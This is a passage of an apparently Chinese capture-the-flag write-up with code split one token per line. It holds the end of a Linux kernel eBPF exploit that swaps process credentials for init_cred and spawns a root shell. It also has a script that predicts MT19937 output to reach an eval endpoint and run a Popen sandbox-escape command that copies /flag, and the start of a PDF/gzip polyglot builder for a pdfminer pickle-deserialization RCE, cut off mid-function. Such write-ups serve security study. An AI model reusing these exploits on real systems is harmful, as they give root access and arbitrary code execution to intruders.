0x2b0
+
0x140
]
 
=
 
0x100
;

 
*
(
uint64_t
*
)
&
inbuf
[
0x2b0
+
0x144
]
 
=
 
0xffffffff
;

 
write_cmd
(
1
,
 
0x280
,
 inbuf
)
;

 key 
=
 
0x41
,
 vuln_fd 
=
 
-
1
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x40
;
 i
++
)
{

 
if
 
(
bpf_lookup_elem
(
spray_fd
[
i
]
,
 
&
key
,
 
&
outbuf
)
 
>=
 
0
)
{

 vuln_fd 
=
 spray_fd
[
i
]
;

 
break
;

 
}

 
}

 
if
 
(
vuln_fd 
==
 
-
1
)
{

 
error_quit
(
"Failed to find the vuln fd"
)
;

 
}

 
 
printf
(
"Begin to find the cred.\n"
)
;

 
uint64_t
 cred 
=
 
0
,
 nsproxy 
=
 
0
,
 init_nsproxy 
=
 kernelbase 
+
 
0x2c729c0
,
 init_cred 
=
 kernelbase 
+
 
0x2c72ea0
,
 init_fs 
=
 kernelbase 
+
 
0x2daeb80
;

 
int
 stop 
=
 
0
;

 pid_t processes
[
0x100
]
;

 
spawn_processes
(
processes
)
;

 
for
 
(
int
 i 
=
 
0
;
 i 
<
 
0x1000
*
0x1000
 
&&
 
!
stop
;
 i
++
)
{

 
memset
(
outbuf
,
 
0
,
 
0x100
)
;

 
if
 
(
bpf_lookup_elem
(
vuln_fd
,
 
&
i
,
 
&
outbuf
)
 
<
 
0
)
{

 
error_quit
(
"Failed to get elem"
)
;

 
}

 
for
(
int
 j 
=
 
0
;
 j 
<
 
0x100
;
 j
+=
8
)
{

 
if
 
(
memcmp
(
&
outbuf
[
j
]
,
 
"0rb1t123"
,
 
8
)
 
==
 
0
)
{

 cred 
=
 
*
(
uint64_t
*
)
&
outbuf
[
j
-
0x10
]
;

 cred 
=
 cred 
==
 
0
 
?
 
*
(
uint64_t
*
)
&
outbuf
[
j
-
0x8
]
 
:
 cred
;

 nsproxy 
=
 
*
(
uint64_t
*
)
&
outbuf
[
j
+
0x58
]
;

 
printf
(
"cred: %p nsproxy: %p\n"
,
 cred
,
 nsproxy
)
;

 
if
 
(
cred 
!=
 
0
 
&&
 nsproxy 
!=
 
0
)
{

 
*
(
uint64_t
*
)
&
outbuf
[
j
-
0x10
]
 
=
 init_cred
;

 
*
(
uint64_t
*
)
&
outbuf
[
j
+
0x58
]
 
=
 init_nsproxy
;

 
*
(
uint64_t
*
)
&
outbuf
[
j
+
0x40
]
 
=
 init_fs
;

 
puts
(
"Find it."
)
;

 
if
 
(
bpf_update_elem
(
vuln_fd
,
 
&
i
,
 
&
outbuf
,
 
0
)
 
<
 
0
)
{

 
error_quit
(
"Failed to get elem"
)
;

 
}

 
puts
(
"Success change the cred and nsproxy"
)
;

 stop 
=
 
1
;

 
break
;

 
}

 
}

 
}

 
}

 
write
(
1
,
 
"ROOOOOOOOOOOT\n"
,
 
14
)
;
 
 
spawn_root_shell
(
processes
)
;
 

}

int
 
main
(
)
{
 
 
save_user_land
(
)
;

 
exploit
(
)
;

 
if
 
(
getuid
(
)
 
!=
 
0
)
{

 
puts
(
"Not root."
)
;

 
exit
(
1
)
;

 
}

 
char
 buf
[
0x100
]
 
=
 
{
0
}
;

 
int
 fd 
=
 
open
(
"/dev/vda"
,
 O_RDONLY
)
;

 
if
 
(
fd 
<
 
0
)
{

 
puts
(
"File open error."
)
;

 
exit
(
1
)
;

 
}

 
read
(
fd
,
 buf
,
 
0x100
)
;

 
write
(
1
,
 buf
,
 
0x100
)
;

}
```

## WEB

### guess

查看源码,找到关键点，考察伪随机数

```bash
观察 
624
 个 
32
 位输出 → 可以完全恢复内部状态。
恢复状态后 → 可以预测之后生成的所有随机数。
即
使用现有 Python 库或脚本（如 mt19937predictor）把这 
624
 个输出“逆转”成 MT 内部状态。
内部状态恢复后，直接调用 MT 的 getrandbits
(
32
)
 模拟生成下一次 key2。
```

```python
rd 
=
 random
.
Random
(
)

def
 
generate_random_string
(
)
:

 
return
 
str
(
rd
.
getrandbits
(
32
)
)
```

而当传入的key1!=key2时，会回显出这个key2的值，正是利用回显的key2,我们可以大量爆破然后预测key2的值

```python
if
 payload
:

 a
=
eval
(
payload
,
 
{
'__builtin__'
:
{
}
}
)
```

成功后即可执行任意python代码 脚本

```python
import
 requests

from
 mt19937predictor 
import
 MT19937Predictor

BASE_URL 
=
 
"http://49.232.42.74:32642"

API_URL 
=
 
f"
{
BASE_URL
}
/api"

predictor 
=
 MT19937Predictor
(
)

session
=
"eyJ1c2VyX2lkIjoiMTY3MTMwNjIxMyIsInVzZXJuYW1lIjoiYXNkIn0.aM5hIw.5jIpRih9JwJO4qRKinlSKpatkpY"

print
(
"[*] 收集 key2 输出..."
)

key2_list 
=
 
[
]

for
 i 
in
 
range
(
624
)
:

 resp 
=
 requests
.
post
(
API_URL
,
 json
=
{
"key"
:
 
"ads"
}
,
cookies
=
{
"session"
:
session
}
)
 
# key1 != key2

 data 
=
 resp
.
json
(
)

 
print
(
data
)

 key2 
=
 
int
(
data
[
'message'
]
.
split
(
':'
)
[
1
]
)

 key2_list
.
append
(
key2
)

 
if
 
(
i
+
1
)
 
%
 
50
 
==
 
0
:

 
print
(
f"收集 
{
i
+
1
}
/624"
)

for
 val 
in
 key2_list
:

 predictor
.
setrandbits
(
val
,
 
32
)

predicted_key2 
=
 predictor
.
getrandbits
(
32
)

print
(
f"[*] 预测下一个 key2: 
{
predicted_key2
}
"
)

payload 
=
 
"[cls for cls in ().__class__.__base__.__subclasses__() if cls.__name__=='Popen'][0]('mkdir -p static && cat /flag > static/flag.txt', shell=True)"

resp 
=
 requests
.
post
(
API_URL
,
 json
=
{
"key"
:
 predicted_key2
,
 
"payload"
:
 payload
}
,
cookies
=
{
"session"
:
session
}
)

print
(
"[*] /api 响应："
,
 resp
.
text
)

print
(
"[*] 攻击完成,请访问 /static/flag.txt 查看结果"
)
```

随便注册登录拿到一段session，运行脚本即可执行任意代码 这边做的时候默认builtins被禁了，原来源码是 __builtin__ （）那很小丑了

```python
[
cls 
for
 cls 
in
 
(
)
.
__class__
.
__base__
.
__subclasses__
(
)
 
if
 cls
.
__name__
==
'Popen'
]
[
0
]
(
'id'
,
 shell
=
True
)
```

即可执行命令 当前环境无curl，所以想要反弹shell，但是引号有问题一直没成功，知道/flag路径，直接外带到static目录直接读取

```bash
mkdir
 
-p
 static 
&&
 
cat
 /flag 
>
 static/flag.txt
```

成功拿到flag

### pdf2text

CMap 链，反序列化 RCE

```python
@classmethod

def
 
_load_data
(
cls
,
 name
:
 
str
)
 
-
>
 Any
:

 name 
=
 name
.
replace
(
"\0"
,
 
""
)

 filename 
=
 
"%s.pickle.gz"
 
%
 name
 log
.
debug
(
"loading: %r"
,
 name
)

 cmap_paths 
=
 
(

 os
.
environ
.
get
(
"CMAP_PATH"
,
 
"/usr/share/pdfminer/"
)
,

 os
.
path
.
join
(
os
.
path
.
dirname
(
__file__
)
,
 
"cmap"
)
,

 
)

 
for
 directory 
in
 cmap_paths
:

 path 
=
 os
.
path
.
join
(
directory
,
 filename
)

 
if
 os
.
path
.
exists
(
path
)
:

 gzfile 
=
 gzip
.
open
(
path
)

 
try
:

 
return
 
type
(
str
(
name
)
,
 
(
)
,
 pickle
.
loads
(
gzfile
.
read
(
)
)
)

 
finally
:

 gzfile
.
close
(
)

 
else
:

 
raise
 CMapDB
.
CMapNotFound
(
name
)
```

pdf 解析，Polyglot 混合文件类型绕过

```python
try
:

 
# just if is a pdf

 parser 
=
 PDFParser
(
io
.
BytesIO
(
pdf_content
)
)

 doc 
=
 PDFDocument
(
parser
)

except
 Exception 
as
 e
:

 
return
 
str
(
e
)
,
 
500
```

生成两个文件，Polyglot 绕过限制落地留下 pickle 代码，pdf 触发 CMap 链子

把完整 PDF 放进 GZIP 的 FEXTRA，同时在 GZIP 里放 pickle 负载

1.py

```python
import
 zlib
,
 struct
,
 pickle
,
 binascii

def
 
build_pdf
(
abs_base
:
 
int
)
 
-
>
 
bytes
:

 header 
=
 
b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n"

 
def
 
obj
(
n
,
 body
:
 
bytes
)
:
 
return
 
f"
{
n
}
 0 obj\n"
.
encode
(
)
+
body
+
b"\nendobj\n"

 objs 
=
 
[
]

 objs
.
append
(
obj
(
1
,
 
b"<< /Type /Catalog /Pages 2 0 R >>"
)
)

 objs
.
append
(
obj
(
2
,
 
b"<< /Type /Pages /Count 1 /Kids [3 0 R] >>"
)
)

 page 
=
 
b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Resources << /Font << /F1 4 0 R >> >> /Contents 5 0 R >>"

 objs
.
append
(
obj
(
3
,
 page
)
)

 objs
.
append
(
obj
(
4
,
 
b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>"
)
)

 stream 
=
 
b"BT /F1 12 Tf (hello polyglot) Tj ET"

 objs
.
append
(
obj
(
5
,
 
b"<< /Length %d >>\nstream\n"
 
%
 
len
(
stream
)
 
+
 stream 
+
 
b"\nendstream"
)
)

 body 
=
 header
 offsets_abs 
=
 
[
]

 cursor_abs 
=
 abs_base 
+
 
len
(
header
)

 
for
 o 
in
 objs
:

 offsets_abs
.
append
(
cursor_abs
)

 body 
+=
 o
 cursor_abs 
+=
 
len
(
o
)

 
# xref stream (/W [1 4 2])：type(1B)+offset(4B BE)+gen(2B)

 entries 
=
 
[
b"\x01"
 
+
 struct
.
pack
(
">I"
,
 off
)
 
+
 
b"\x00\x00"
 
for
 off 
in
 offsets_abs
]

 xref_stream 
=
 zlib
.
compress
(
b""
.
join
(
entries
)
)

 xref_obj 
=
 
(

 
b"6 0 obj\n"

 
b"<< /Type /XRef /Size 7 /Root 1 0 R /W [1 4 2] /Index [1 5] "

 
b"/Filter /FlateDecode /Length "
 
+
 
str
(
len
(
xref_stream
)
)
.
encode
(
)
 
+
 
b" >>\nstream\n"
 
+

 xref_stream 
+
 
b"\nendstream\nendobj\n"

 
)

 startxref_abs 
=
 abs_base 
+
 
len
(
body
)

 trailer 
=
 
b"startxref\n"
 
+
 
str
(
startxref_abs
)
.
encode
(
)
 
+
 
b"\n%%EOF\n"

 
return
 body 
+
 xref_obj 
+
 trailer

def
 
build_gzip_with_extra
(
extra_pdf
:
 
bytes
,
 payload
:
 
bytes
)
 
-
>
```
